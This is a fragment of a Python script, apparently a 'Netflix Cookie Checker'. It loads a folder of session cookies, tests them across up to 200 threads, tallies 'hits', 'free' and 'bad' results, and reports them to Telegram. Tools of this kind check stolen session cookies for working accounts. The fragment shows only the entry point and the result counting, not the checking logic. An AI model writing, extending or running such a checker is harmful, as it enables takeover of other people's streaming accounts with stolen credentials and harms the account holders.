    set_console_title(f"Done Hits {counts['hits']} Free {counts['free']} Bad {counts['bad']} Err {counts['errors']}")
    print(f"Finished ({total} tasks): {counts}")


def main():
    signal.signal(signal.SIGINT, _signal_handler)
    signal.signal(signal.SIGTERM, _signal_handler)
    create_base_folders()
    cleanup_stale_temp_files()
    config, config_path = load_config()
    tg = config["notifications"]["telegram"]
    print(f"Netflix Cookie Checker v{APP_VERSION} | Config: {config_path} | Effect: {resolve_telegram_effect_id(tg) or 'OFF'}")

    source = os.getenv("COOKIE_SOURCE", "").strip()
    if not source and is_tty():
        source = input("Enter cookie folder or file path [cookies]: ").strip() or "cookies"
    source = source or cookies_folder

    try:
        threads = int(os.getenv("THREADS", "") or (input("Threads [20]: ").strip() if is_tty() else "20") or "20")
        threads = max(1, min(200, threads))
    except Exception:
        threads = 20

    check_cookies(source, threads, config)


if __name__ == "__main__":
    main()
